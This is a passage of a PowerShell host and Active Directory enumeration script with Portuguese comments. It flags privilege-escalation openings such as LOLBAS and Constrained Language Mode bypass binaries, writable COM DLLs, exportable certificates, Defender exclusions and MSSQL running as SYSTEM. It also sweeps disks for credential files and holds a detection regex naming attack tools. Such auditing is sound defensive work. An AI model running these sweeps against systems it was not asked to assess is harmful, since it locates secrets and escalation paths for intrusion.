    "=== SID History (privilege escalation via SID injection) ===" | Out-File $Out -Append -Encoding utf8
    try {
        $sidHistSearch = [adsisearcher]"(sIDHistory=*)"
        $sidHistSearch.PropertiesToLoad.AddRange(@("cn","distinguishedname","sidhistory","objectclass"))
        $results = $sidHistSearch.FindAll()
        foreach ($r in $results) {
            $cn = ($r.Properties["cn"] | Select-Object -First 1)
            $dn = ($r.Properties["distinguishedname"] | Select-Object -First 1)
            $sidCount = $r.Properties["sidhistory"].Count
            "  $cn ($dn) -- $sidCount SID(s) in history" | Out-File $Out -Append -Encoding utf8
            Add-Finding -Category "SID History" -Item $cn -Detail "$sidCount SID(s) -- possivel privesc via SID history injection" -Severity High
        }
        if ($results.Count -eq 0) { "[info] Nenhum objeto com SID History" | Out-File $Out -Append -Encoding utf8 }
    } catch { "[info] SID History: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }
}

# --- Pre-created computer accounts ---
Try-Sec "PRE-CREATED COMPUTER ACCOUNTS" {
    "=== Pre-Created Computer Accounts (password = hostname lowercase) ===" | Out-File $Out -Append -Encoding utf8
    try {
        $preCreated = [adsisearcher]"(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=32))"
        $preCreated.PropertiesToLoad.AddRange(@("cn","dnshostname","whencreated","useraccountcontrol"))
        $results = $preCreated.FindAll()
        foreach ($r in $results) {
            $cn = ($r.Properties["cn"] | Select-Object -First 1)
            $created = ($r.Properties["whencreated"] | Select-Object -First 1)
            "  Pre-created: $cn (created: $created)" | Out-File $Out -Append -Encoding utf8
            Add-Finding -Category "Pre-Created Computer" -Item $cn -Detail "PASSWD_NOTREQD set -- senha padrao = hostname lowercase" -Severity High
        }
    } catch { "[info] Pre-created: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }
}

# --- Stale/inactive accounts ---
Try-Sec "STALE ACCOUNTS" -SkipOnQuick {
    "=== Stale/Inactive AD Accounts ===" | Out-File $Out -Append -Encoding utf8
    try {
        $threshold = (Get-Date).AddDays(-90).ToFileTime()
        $staleSearch = [adsisearcher]"(&(objectCategory=user)(lastLogonTimestamp<=$threshold)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))"
        $staleSearch.PropertiesToLoad.AddRange(@("samaccountname","lastlogontimestamp","admincount"))
        $staleSearch.SizeLimit = 50
        $stales = $staleSearch.FindAll()
        $adminStales = @()
        foreach ($s in $stales) {
            $name = ($s.Properties["samaccountname"] | Select-Object -First 1)
            $adminCount = ($s.Properties["admincount"] | Select-Object -First 1)
            if ($adminCount -eq 1) { $adminStales += $name }
        }
        "$($stales.Count) contas inativas (>90 dias, habilitadas)" | Out-File $Out -Append -Encoding utf8
        if ($adminStales.Count -gt 0) {
            Add-Finding -Category "Stale Admin Account" -Item ($adminStales -join ", ") -Detail "Admin account inativa >90 dias e habilitada -- target para takeover" -Severity High
        }
        if ($stales.Count -gt 20) {
            Add-Finding -Category "Stale Accounts" -Item "$($stales.Count) contas" -Detail "Muitas contas inativas habilitadas -- superficie de ataque expandida" -Severity Medium
        }
    } catch { "[info] Stale: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }
}

# --- Constrained Language Mode bypass indicators ---
Try-Sec "CLM BYPASS INDICATORS" {
    "=== Constrained Language Mode Bypass ===" | Out-File $Out -Append -Encoding utf8
    $clm = $ExecutionContext.SessionState.LanguageMode
    "Current LanguageMode: $clm" | Out-File $Out -Append -Encoding utf8
    if ($clm -eq 'ConstrainedLanguage') {
        # Check for bypass paths
        $bypassPaths = @("C:\Windows\Temp","$env:TEMP","$env:USERPROFILE")
        foreach ($bp in $bypassPaths) {
            $wdac = Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows\DeviceGuard" -ErrorAction SilentlyContinue
            if ($wdac.DeployConfigCIPolicy) {
                "  WDAC Policy: $($wdac.DeployConfigCIPolicy)" | Out-File $Out -Append -Encoding utf8
            }
        }
        # Check if MSBuild is available (CLM bypass)
        $msbuild = @(
            "$env:SYSTEMROOT\Microsoft.NET\Framework\v4.0.30319\MSBuild.exe",
            "$env:SYSTEMROOT\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe"
        )
        foreach ($mb in $msbuild) {
            if (Test-Path $mb) {
                "  MSBuild: $mb (CLM bypass via inline task)" | Out-File $Out -Append -Encoding utf8
                Add-Finding -Category "CLM Bypass" -Item "MSBuild" -Detail "$mb -- pode executar C# inline em FullLanguage" -Severity High
            }
        }
        # InstallUtil
        $installUtil = Get-ChildItem "$env:SYSTEMROOT\Microsoft.NET" -Recurse -Filter "InstallUtil.exe" -ErrorAction SilentlyContinue | Select-Object -First 1
        if ($installUtil) {
            Add-Finding -Category "CLM Bypass" -Item "InstallUtil" -Detail "$($installUtil.FullName) -- bypass via custom installer" -Severity High
        }
    }
    # Check for WDAC/AppLocker bypass binaries (LOLBAS)
    $lolbas = @(
        @{Name="cmstp.exe";Path="$env:SYSTEMROOT\System32\cmstp.exe";Desc="CMSTP UAC bypass / AppLocker bypass"},
        @{Name="mshta.exe";Path="$env:SYSTEMROOT\System32\mshta.exe";Desc="HTA execution bypass"},
        @{Name="regsvr32.exe";Path="$env:SYSTEMROOT\System32\regsvr32.exe";Desc="Squiblydoo / AppLocker bypass"},
        @{Name="rundll32.exe";Path="$env:SYSTEMROOT\System32\rundll32.exe";Desc="DLL execution"},
        @{Name="wmic.exe";Path="$env:SYSTEMROOT\System32\wbem\wmic.exe";Desc="XSL script execution"},
        @{Name="certutil.exe";Path="$env:SYSTEMROOT\System32\certutil.exe";Desc="Download / encode-decode"},
        @{Name="bitsadmin.exe";Path="$env:SYSTEMROOT\System32\bitsadmin.exe";Desc="File download via BITS"}
    )
    "=== LOLBAS Binaries ===" | Out-File $Out -Append -Encoding utf8
    foreach ($lb in $lolbas) {
        if (Test-Path $lb.Path) {
            "  [+] $($lb.Name): $($lb.Desc)" | Out-File $Out -Append -Encoding utf8
        }
    }
}

# --- Credential file sweep (broad search for common secret files) ---
Try-Sec "CREDENTIAL FILE SWEEP" -SkipOnQuick {
    "=== Credential File Sweep ===" | Out-File $Out -Append -Encoding utf8
    $patterns = @(
        @{Name="web.config";Pattern="web.config";Rx='(?i)(connectionstring|password|pwd)'},
        @{Name="appsettings.json";Pattern="appsettings*.json";Rx='(?i)(password|secret|connectionstring|apikey)'},
        @{Name=".env";Pattern=".env";Rx='(?i)(password|secret|token|key)='},
        @{Name="docker-compose";Pattern="docker-compose*.yml";Rx='(?i)(password|secret|token)'},
        @{Name="wp-config.php";Pattern="wp-config.php";Rx='(?i)(DB_PASSWORD|AUTH_KEY|SECRET)'},
        @{Name="config.php";Pattern="config.php";Rx='(?i)(password|secret|db_pass)'},
        @{Name=".pgpass";Pattern=".pgpass";Rx='.'},
        @{Name="shadow";Pattern="shadow";Rx='^\w+:\$'},
        @{Name="id_rsa";Pattern="id_rsa";Rx='.'},
        @{Name="*.pfx";Pattern="*.pfx";Rx=$null},
        @{Name="*.p12";Pattern="*.p12";Rx=$null},
        @{Name="*.key";Pattern="*.key";Rx='PRIVATE KEY'},
        @{Name="*.kdbx";Pattern="*.kdbx";Rx=$null}
    )
    $searchPaths = @("C:\inetpub","C:\Users","C:\ProgramData","C:\Scripts","D:\") | Where-Object { $_ -and (Test-Path $_ -ErrorAction SilentlyContinue) }
    foreach ($sp in $searchPaths) {
        foreach ($p in $patterns) {
            try {
                $files = Get-ChildItem $sp -Recurse -Filter $p.Pattern -ErrorAction SilentlyContinue -Depth 5 -Force | Select-Object -First 10
                foreach ($f in $files) {
                    $interesting = $false
                    if ($null -eq $p.Rx) {
                        $interesting = $true
                    } else {
                        $content = Get-Content $f.FullName -TotalCount 50 -ErrorAction SilentlyContinue
                        if ($content -match $p.Rx) { $interesting = $true }
                    }
                    if ($interesting) {
                        "  [!] $($p.Name): $($f.FullName) ($($f.Length) bytes)" | Out-File $Out -Append -Encoding utf8
                        $sev = if ($f.Extension -match '\.pfx|\.p12|\.kdbx|\.key') { 'Critical' } elseif ($f.Name -match 'shadow|id_rsa|\.pgpass') { 'Critical' } else { 'High' }
                        Add-Finding -Category "Credential File" -Item $f.Name -Detail "Path=$($f.FullName) Size=$($f.Length)" -Severity $sev
                    }
                }
            } catch { }
        }
    }
}

# --- Antivirus exclusion abuse (broad) ---
Try-Sec "AV EXCLUSION PATHS (BROAD)" {
    "=== AV Exclusion Paths (Broad Detection) ===" | Out-File $Out -Append -Encoding utf8
    # Windows Defender (already in main, but check process exclusions too)
    try {
        $mp = Get-MpPreference -ErrorAction SilentlyContinue
        if ($mp) {
            if ($mp.ExclusionProcess) {
                foreach ($ep in $mp.ExclusionProcess) {
                    "  Process Exclusion: $ep" | Out-File $Out -Append -Encoding utf8
                    Add-Finding -Category "AV Process Exclusion" -Item $ep -Detail "Defender ignora este processo -- bypass de deteccao" -Severity High
                }
            }
            if ($mp.ExclusionExtension) {
                foreach ($ee in $mp.ExclusionExtension) {
                    "  Extension Exclusion: $ee" | Out-File $Out -Append -Encoding utf8
                    Add-Finding -Category "AV Extension Exclusion" -Item $ee -Detail "Defender ignora extensao .$ee" -Severity High
                }
            }
            if ($mp.ExclusionIpAddress) {
                foreach ($ei in $mp.ExclusionIpAddress) {
                    "  IP Exclusion: $ei" | Out-File $Out -Append -Encoding utf8
                    Add-Finding -Category "AV IP Exclusion" -Item $ei -Detail "Defender ignora trafego de $ei" -Severity Medium
                }
            }
            # Attack Surface Reduction rules status
            $asr = $mp.AttackSurfaceReductionRules_Actions
            if (-not $asr -or $asr.Count -eq 0) {
                Add-Finding -Category "ASR Rules" -Item "Nenhuma regra ASR" -Detail "Attack Surface Reduction nao configurado" -Severity Medium
            }
        }
    } catch { }
}

# --- MSSQL instances ---
Try-Sec "MSSQL INSTANCES" {
    "=== MSSQL Instances ===" | Out-File $Out -Append -Encoding utf8
    $sqlInstances = Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server\Instance Names\SQL" -ErrorAction SilentlyContinue
    if ($sqlInstances) {
        $sqlInstances.PSObject.Properties | Where-Object { $_.Name -notmatch '^PS' } | ForEach-Object {
            $instName = $_.Name
            $instPath = $_.Value
            "  Instance: $instName ($instPath)" | Out-File $Out -Append -Encoding utf8
            # Check for xp_cmdshell enablement
            $sqlReg = Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server\$instPath\MSSQLServer" -ErrorAction SilentlyContinue
            # Check service account
            $sqlSvc = Get-CimInstance Win32_Service -ErrorAction SilentlyContinue | Where-Object { $_.Name -match "MSSQL.*$instName" -or $_.Name -eq 'MSSQLSERVER' }
            if ($sqlSvc) {
                $svcAccount = $sqlSvc.StartName
                "    ServiceAccount: $svcAccount" | Out-File $Out -Append -Encoding utf8
                if ($svcAccount -match 'LocalSystem|NT AUTHORITY\\SYSTEM') {
                    Add-Finding -Category "MSSQL" -Item $instName -Detail "Rodando como SYSTEM -- xp_cmdshell = shell SYSTEM" -Severity Critical
                } elseif ($svcAccount -match '\\') {
                    Add-Finding -Category "MSSQL" -Item $instName -Detail "Service account: $svcAccount -- possivel domain account" -Severity Medium
                }
            }
        }
    }
    # Check for SQL Server browser
    $sqlBrowser = Get-Service SQLBrowser -ErrorAction SilentlyContinue
    if ($sqlBrowser -and $sqlBrowser.Status -eq 'Running') {
        "  SQL Browser: Running" | Out-File $Out -Append -Encoding utf8
        Add-Finding -Category "MSSQL" -Item "SQL Browser" -Detail "SQL Browser ativo -- enumerar instancias via UDP 1434" -Severity Info
    }
}

# --- Linked SQL Servers ---
Try-Sec "MSSQL LINKED SERVERS" {
    "=== MSSQL Linked Servers ===" | Out-File $Out -Append -Encoding utf8
    $sqlInstances = Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server\Instance Names\SQL" -ErrorAction SilentlyContinue
    if ($sqlInstances) {
        $sqlInstances.PSObject.Properties | Where-Object { $_.Name -notmatch '^PS' } | ForEach-Object {
            $instPath = $_.Value
            $linkedPath = "HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server\$instPath\Providers"
            if (Test-Path $linkedPath) {
                "  Linked Server providers in $instPath" | Out-File $Out -Append -Encoding utf8
                Get-ChildItem $linkedPath -ErrorAction SilentlyContinue | ForEach-Object {
                    "    Provider: $($_.PSChildName)" | Out-File $Out -Append -Encoding utf8
                }
            }
        }
    }
}

# --- Recently accessed files (evidence of admin activity) ---
Try-Sec "RECENT FILES" -SkipOnQuick {
    "=== Recent Files / Jump Lists ===" | Out-File $Out -Append -Encoding utf8
    $recentDir = "$env:APPDATA\Microsoft\Windows\Recent"
    if (Test-Path $recentDir) {
        $recentFiles = Get-ChildItem $recentDir -Filter "*.lnk" -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending | Select-Object -First 30
        foreach ($rf in $recentFiles) {
            try {
                $shell = New-Object -ComObject WScript.Shell
                $shortcut = $shell.CreateShortcut($rf.FullName)
                $target = $shortcut.TargetPath
                if ($target -match '(?i)\\\\|password|vault|keepass|\.kdbx|\.pfx|\.key|credential|secret|backup') {
                    "  [!] $($rf.Name) -> $target" | Out-File $Out -Append -Encoding utf8
                    Add-Finding -Category "Recent File" -Item $rf.Name -Detail "Target=$target -- arquivo recente interessante" -Severity Medium
                }
            } catch { }
        }
    }
}

# --- Active sessions (qwinsta / query user) ---
Try-Sec "ACTIVE SESSIONS" {
    "=== Active Sessions ===" | Out-File $Out -Append -Encoding utf8
    $sessions = qwinsta 2>$null
    if ($sessions) {
        $sessions | Out-File $Out -Append -Encoding utf8
        $activeSessions = $sessions | Where-Object { $_ -match 'Active' -and $_ -notmatch 'services|console.*rdp-tcp' }
        foreach ($as in $activeSessions) {
            "  [+] $($as.Trim())" | Out-File $Out -Append -Encoding utf8
        }
    }
    $loggedOn = query user 2>$null
    if ($loggedOn) {
        $loggedOn | Out-File $Out -Append -Encoding utf8
    }
}

# --- Installed certificates with private key ---
Try-Sec "CERTIFICATES WITH PRIVATE KEY" {
    "=== Certificates with Exportable Private Key ===" | Out-File $Out -Append -Encoding utf8
    $certStores = @("Cert:\CurrentUser\My","Cert:\LocalMachine\My")
    foreach ($store in $certStores) {
        try {
            $certs = Get-ChildItem $store -ErrorAction SilentlyContinue
            foreach ($cert in $certs) {
                if ($cert.HasPrivateKey) {
                    $exportable = $false
                    try {
                        $key = $cert.PrivateKey
                        if ($key -and $key.CspKeyContainerInfo.Exportable) { $exportable = $true }
                    } catch { }
                    "  $store\$($cert.Thumbprint) | Subject=$($cert.Subject) | PrivKey=YES | Exportable=$exportable" | Out-File $Out -Append -Encoding utf8
                    if ($exportable) {
                        Add-Finding -Category "Certificate" -Item $cert.Subject -Detail "Private key exportavel em $store -- pode ser extraido via Export-PfxCertificate" -Severity High
                    } else {
                        Add-Finding -Category "Certificate" -Item $cert.Subject -Detail "Private key presente (non-exportable) em $store" -Severity Medium
                    }
                }
            }
        } catch { }
    }
}

# --- EventLog for failed logons (brute force detection) ---
Try-Sec "FAILED LOGON EVENTS" -SkipOnQuick {
    "=== Failed Logon Events (last 24h, Event ID 4625) ===" | Out-File $Out -Append -Encoding utf8
    try {
        $yesterday = (Get-Date).AddDays(-1)
        $events = Get-WinEvent -FilterHashtable @{LogName='Security';Id=4625;StartTime=$yesterday} -MaxEvents 50 -ErrorAction SilentlyContinue
        if ($events) {
            $grouped = $events | ForEach-Object {
                $xml = [xml]$_.ToXml()
                $targetUser = ($xml.Event.EventData.Data | Where-Object { $_.Name -eq 'TargetUserName' }).'#text'
                $sourceIp = ($xml.Event.EventData.Data | Where-Object { $_.Name -eq 'IpAddress' }).'#text'
                $logonType = ($xml.Event.EventData.Data | Where-Object { $_.Name -eq 'LogonType' }).'#text'
                [pscustomobject]@{User=$targetUser;IP=$sourceIp;LogonType=$logonType}
            } | Group-Object User | Sort-Object Count -Descending
            foreach ($g in $grouped) {
                $ips = ($g.Group | Select-Object -ExpandProperty IP -Unique) -join ", "
                "  $($g.Name): $($g.Count) falhas de $ips" | Out-File $Out -Append -Encoding utf8
                if ($g.Count -ge 10) {
                    Add-Finding -Category "Brute Force" -Item $g.Name -Detail "$($g.Count) logon failures em 24h de $ips" -Severity High
                }
            }
            "$($events.Count) eventos 4625 nas ultimas 24h" | Out-File $Out -Append -Encoding utf8
        }
    } catch { "[info] Event 4625: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }
}

# --- PowerShell ScriptBlock log mining ---
Try-Sec "SCRIPTBLOCK LOG MINING" -SkipOnQuick {
    "=== PowerShell ScriptBlock Log (suspicious commands) ===" | Out-File $Out -Append -Encoding utf8
    try {
        $sbEvents = Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-PowerShell/Operational';Id=4104} -MaxEvents 200 -ErrorAction SilentlyContinue
        $suspRx = '(?i)(mimikatz|invoke-mimikatz|sekurlsa|kerberos::|lsadump|invoke-bloodhound|sharphound|rubeus|certify|invoke-inveigh|powerup|invoke-allchecks|amsibypass|amsi\.dll|disable-realtimemonitoring|set-mppreference|downloadstring|downloadfile|iex\(|invoke-expression.*http|encodedcommand|frombase64|bypass|nishang|empire|covenant|meterpreter|reverse.shell|invoke-smbexec|invoke-wmiexec|invoke-dcomexec|invoke-psexec|psremoting|enter-pssession|new-pssession)'
        $hits = $sbEvents | Where-Object { $_.Message -match $suspRx } | Select-Object -First 20
        foreach ($h in $hits) {
            $snippet = ($h.Message -split "`n" | Select-Object -First 2) -join " "
            if ($snippet.Length -gt 200) { $snippet = $snippet.Substring(0, 200) + "..." }
            "  [!] $($h.TimeCreated): $snippet" | Out-File $Out -Append -Encoding utf8
            Add-Finding -Category "Suspicious ScriptBlock" -Item "EventID 4104" -Detail "$($h.TimeCreated): $snippet" -Severity Critical
        }
    } catch { "[info] ScriptBlock: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }
}

# --- Sysmon detection ---
Try-Sec "SYSMON DETECTION" {
    "=== Sysmon ===" | Out-File $Out -Append -Encoding utf8
    $sysmonSvc = Get-Service Sysmon,Sysmon64 -ErrorAction SilentlyContinue
    if ($sysmonSvc) {
        foreach ($s in $sysmonSvc) {
            "  Sysmon: $($s.Name) = $($s.Status)" | Out-File $Out -Append -Encoding utf8
            if ($s.Status -eq 'Running') {
                Add-Finding -Category "Detection" -Item "Sysmon Active" -Detail "$($s.Name) rodando -- monitoramento de processos/rede/registry" -Severity Info
                # Try to find config
                $sysmonDriver = Get-ChildItem "HKLM:\SYSTEM\CurrentControlSet\Services\Sysmon*" -ErrorAction SilentlyContinue
                if ($sysmonDriver) {
                    $config = (fltmc instances 2>$null) | Where-Object { $_ -match 'SysmonDrv|Sysmon' }
                    if ($config) { "  Filter: $($config.Trim())" | Out-File $Out -Append -Encoding utf8 }
                }
            }
        }
    } else {
        "[info] Sysmon nao detectado" | Out-File $Out -Append -Encoding utf8
        Add-Finding -Category "Detection Gap" -Item "Sysmon ausente" -Detail "Sysmon nao instalado -- sem visibilidade de processos/rede detalhada" -Severity Medium
    }
}

# --- Event Tracing for Windows (ETW providers of interest) ---
Try-Sec "ETW THREAT INTEL" {
    "=== ETW Threat Intelligence Provider ===" | Out-File $Out -Append -Encoding utf8
    try {
        $etwProviders = logman query providers 2>$null
        $threatIntel = $etwProviders | Where-Object { $_ -match 'Threat.*Intel|EtwTi|Microsoft-Windows-Threat-Intelligence' }
        if ($threatIntel) {
            "  [!] ETW Threat Intelligence provider ativo" | Out-File $Out -Append -Encoding utf8
            $threatIntel | Out-File $Out -Append -Encoding utf8
            Add-Finding -Category "Detection" -Item "ETW ThreatIntel" -Detail "Microsoft-Windows-Threat-Intelligence ETW ativo -- monitoramento kernel-level" -Severity Info
        }
    } catch { }
}

# --- Net-NTLMv1 downgrade config ---
Try-Sec "NET-NTLMv1 DOWNGRADE VECTORS" {
    "=== Net-NTLMv1 Downgrade / Capture Vectors ===" | Out-File $Out -Append -Encoding utf8
    # Check for NTLMv1 from client side
    $lmCompat = (Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa" -ErrorAction SilentlyContinue).LmCompatibilityLevel
    $extendedProtection = (Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa" -ErrorAction SilentlyContinue).SuppressExtendedProtection
    "LmCompatibilityLevel: $lmCompat" | Out-File $Out -Append -Encoding utf8
    "SuppressExtendedProtection: $extendedProtection" | Out-File $Out -Append -Encoding utf8
    # Restricted admin mode for RDP
    $rdpRestricted = (Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa" -ErrorAction SilentlyContinue).DisableRestrictedAdmin
    "DisableRestrictedAdmin: $rdpRestricted" | Out-File $Out -Append -Encoding utf8
    if ($rdpRestricted -eq 0) {
        Add-Finding -Category "RDP" -Item "Restricted Admin Enabled" -Detail "DisableRestrictedAdmin=0 -- PTH via RDP possivel" -Severity High
    }
}

# --- Registered DLLs / COM objects in writable paths ---
Try-Sec "WRITABLE COM DLLS" -SkipOnQuick {
    "=== COM DLLs in Writable Paths ===" | Out-File $Out -Append -Encoding utf8
    try {
        $clsidPath = "HKLM:\SOFTWARE\Classes\CLSID"
        $clsids = Get-ChildItem $clsidPath -ErrorAction SilentlyContinue | Select-Object -First 200
        $found = 0
        foreach ($c in $clsids) {
            $serverPath = Join-Path $c.PSPath "InprocServer32"
            if (Test-Path $serverPath) {
                $dllPath = (Get-ItemProperty $serverPath -ErrorAction SilentlyContinue).'(default)'
                if ($dllPath -and $dllPath -notmatch '^%SystemRoot%|^C:\\Windows|^C:\\Program Files' -and (Test-Path $dllPath -ErrorAction SilentlyContinue)) {
                    $writable = Test-BroadWrite -Path $dllPath
                    if ($writable) {
                        $found++
                        if ($found -le 10) {
                            "  [!] Writable COM DLL: $($c.PSChildName) -> $dllPath" | Out-File $Out -Append -Encoding utf8
                            Add-Finding -Category "COM DLL Hijack" -Item $c.PSChildName -Detail "DLL gravavel: $dllPath" -Severity High
                        }
                    }
                }
            }
        }
        if ($found -gt 10) { "  ... e mais $($found - 10) COM DLLs gravaveis" | Out-File $Out -Append -Encoding utf8 }
    } catch { }
}

# ============================================================
# 14. ESTRUTURA DE DIRETORIOS (ARVORE) -- mapeamento visual da estrutura de arquivos
#    Gera arvore tipo 'tree' para C:\Users, inetpub, ProgramData, Program Files, etc.
#    Util para identificar rapidamente aplicacoes, diretorio web, e arquivos fora do padrao
# ============================================================
Try-Sec "ESTRUTURA DE DIRETORIOS (ARVORE)" -SkipOnQuick {
    $treeRoots = @(@{Path="C:\Users";Depth=3;Label="C:\Users"},@{Path="$env:USERPROFILE";Depth=3;Label="USERPROFILE ($env:USERPROFILE)"},@{Path="C:\inetpub";Depth=4;Label="C:\inetpub"},@{Path="C:\ProgramData";Depth=2;Label="C:\ProgramData"},@{Path="C:\Temp";Depth=3;Label="C:\Temp"},@{Path="C:\Windows\Temp";Depth=2;Label="C:\Windows\Temp"},@{Path="C:\Program Files";Depth=2;Label="C:\Program Files"},@{Path="C:\Program Files (x86)";Depth=2;Label="C:\Program Files (x86)"})
    foreach ($tr in $treeRoots) { if (Test-Path $tr.Path -ErrorAction SilentlyContinue) { "" | Out-File $Out -Append -Encoding utf8; "[ARVORE] $($tr.Label) (profundidade maxima: $($tr.Depth))" | Out-File $Out -Append -Encoding utf8; "$($tr.Label)/" | Out-File $Out -Append -Encoding utf8; Show-Tree -Root $tr.Path -MaxDepth $tr.Depth -MaxItemsPerDir 100 } else { "[ARVORE] $($tr.Label) - nao existe neste host" | Out-File $Out -Append -Encoding utf8 } }
}

# ============================================================
# 15. PRINT SPOOLER -- avaliacao do servico de impressao e superficie de ataque
#    Verifica se o Spooler esta rodando (pre-requisito para PrintNightmare CVE-2021-34527),
#    pipes nomeados (\\.\pipe\spoolss), dependencias RPC, impressoras e drivers instalados,
#    drivers com CVEs conhecidos, e mitigacoes PrintNightmare (RestrictDriverInstallation, RpcAuthnLevel)
# ============================================================
Try-Sec "PRINT SPOOLER" {
    $spoolerAvailable = $false; $spoolerStatus = "desconhecido"; $spoolerStartMode = "desconhecido"; $spoolerPath = "desconhecido"; $spoolerProcess = $false; $pipeAvailable = $false; $rpcAvailable = $false

    "=== Servico Spooler ===" | Out-File $Out -Append -Encoding utf8
    try {
        $svc = Get-Service -Name Spooler -ErrorAction Stop
        $spoolerStatus = "$($svc.Status)"; $spoolerAvailable = ($svc.Status -eq 'Running')
        $cimSvc = Get-CimInstance Win32_Service -Filter "Name='Spooler'" -ErrorAction SilentlyContinue
        if ($cimSvc) { $spoolerStartMode = $cimSvc.StartMode; $spoolerPath = $cimSvc.PathName }
        $svc | Select-Object Name,DisplayName,Status,StartType | Format-List | Out-File $Out -Append -Encoding utf8
        if ($cimSvc) { $cimSvc | Select-Object Name,State,StartMode,StartName,PathName,ProcessId | Format-List | Out-File $Out -Append -Encoding utf8 }
    } catch { "[ERRO] Servico Spooler nao encontrado: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8; $spoolerStatus = "nao encontrado" }

    "=== Processo spoolsv.exe ===" | Out-File $Out -Append -Encoding utf8
    try { $spoolProcs = Get-Process -Name spoolsv -ErrorAction SilentlyContinue; if ($spoolProcs) { $spoolerProcess = $true; $spoolProcs | Select-Object Name,Id,Path,StartTime,@{N='Owner';E={try{(Get-CimInstance Win32_Process -Filter "ProcessId=$($_.Id)").GetOwner().User}catch{''}}} | Format-Table -AutoSize | Out-File $Out -Append -Encoding utf8 } else { "[info] spoolsv.exe nao esta rodando" | Out-File $Out -Append -Encoding utf8 } } catch { }

    "=== Binario do Spooler ===" | Out-File $Out -Append -Encoding utf8
    try { $spoolExe = Join-Path $env:SystemRoot "System32\spoolsv.exe"; if (Test-Path $spoolExe) { $spoolExe | Out-File $Out -Append -Encoding utf8; Get-Item $spoolExe | Select-Object FullName,Length,LastWriteTime,VersionInfo | Format-List | Out-File $Out -Append -Encoding utf8; icacls $spoolExe 2>$null | Out-File $Out -Append -Encoding utf8 } else { "[info] $spoolExe nao encontrado" | Out-File $Out -Append -Encoding utf8 } } catch { }

    "=== Pipe nomeado ===" | Out-File $Out -Append -Encoding utf8
    try { $pipeNames = [System.IO.Directory]::GetFiles("\\.\pipe\"); $spoolPipes = $pipeNames | Where-Object { $_ -match 'spoolss|spooler' }; if ($spoolPipes) { $pipeAvailable = $true; $spoolPipes | ForEach-Object { "PIPE: $_" } | Out-File $Out -Append -Encoding utf8 } else { "[info] Nenhum pipe spoolss encontrado" | Out-File $Out -Append -Encoding utf8 } } catch { }

    "=== RPC (dependencia do Spooler) ===" | Out-File $Out -Append -Encoding utf8
    try { $rpcSvc = Get-Service -Name RpcSs -ErrorAction SilentlyContinue; if ($rpcSvc) { "RpcSs: $($rpcSvc.Status)" | Out-File $Out -Append -Encoding utf8; $rpcAvailable = ($rpcSvc.Status -eq 'Running') }; $rpcPorts = Get-NetTCPConnection -State Listen -ErrorAction SilentlyContinue | Where-Object { $_.LocalPort -in 135,445,139 } | Select-Object LocalAddress,LocalPort,State,OwningProcess,@{N='Process';E={(Get-Process -Id $_.OwningProcess -ErrorAction SilentlyContinue).Name}}; if ($rpcPorts) { $rpcPorts | Format-Table -AutoSize | Out-File $Out -Append -Encoding utf8 } } catch { }

    "=== Impressoras instaladas ===" | Out-File $Out -Append -Encoding utf8
    try { Get-Printer -ErrorAction SilentlyContinue | Select-Object Name,DriverName,PortName,Shared,Published,PrinterStatus,JobCount | Format-Table -AutoSize | Out-File $Out -Append -Encoding utf8 } catch { "[info] Get-Printer indisponivel: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }
    try { Get-CimInstance Win32_Printer -ErrorAction SilentlyContinue | Select-Object Name,DriverName,PortName,Shared,Published,Default,SystemName | Format-Table -AutoSize | Out-File $Out -Append -Encoding utf8 } catch { }

    "=== Get-PrintConfiguration ===" | Out-File $Out -Append -Encoding utf8
    try {
        $printers = Get-Printer -ErrorAction SilentlyContinue
        if ($printers) {
            foreach ($pr in $printers) {
                try {
                    $cfg = Get-PrintConfiguration -PrinterName $pr.Name -ErrorAction SilentlyContinue
                    if ($cfg) { "---- $($pr.Name) ----" | Out-File $Out -Append -Encoding utf8; $cfg | Select-Object PrinterName,Collate,Color,DuplexingMode,PaperSize,NUp | Format-List | Out-File $Out -Append -Encoding utf8 }
                } catch { }
            }
        } else { "[info] Nenhuma impressora para Get-PrintConfiguration" | Out-File $Out -Append -Encoding utf8 }
    } catch { "[info] Get-PrintConfiguration falhou: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }

    "=== Get-PrinterProperty ===" | Out-File $Out -Append -Encoding utf8
    try {
        $printers = Get-Printer -ErrorAction SilentlyContinue
        if ($printers) {
            foreach ($pr in $printers) {
                try {
                    $props = Get-PrinterProperty -PrinterName $pr.Name -ErrorAction SilentlyContinue
                    if ($props) { "---- $($pr.Name) ----" | Out-File $Out -Append -Encoding utf8; $props | Format-Table -AutoSize | Out-File $Out -Append -Encoding utf8 }
                } catch { "[info] Get-PrinterProperty $($pr.Name): $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }
            }
        }
    } catch { "[info] Get-PrinterProperty falhou: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }

    "=== Drivers de impressora ===" | Out-File $Out -Append -Encoding utf8
    try { Get-PrinterDriver -ErrorAction SilentlyContinue | Select-Object Name,Manufacturer,DriverPath,ConfigFile,DataFile,PrinterEnvironment | Format-Table -AutoSize | Out-File $Out -Append -Encoding utf8 } catch { }

    "=== Portas de impressora ===" | Out-File $Out -Append -Encoding utf8
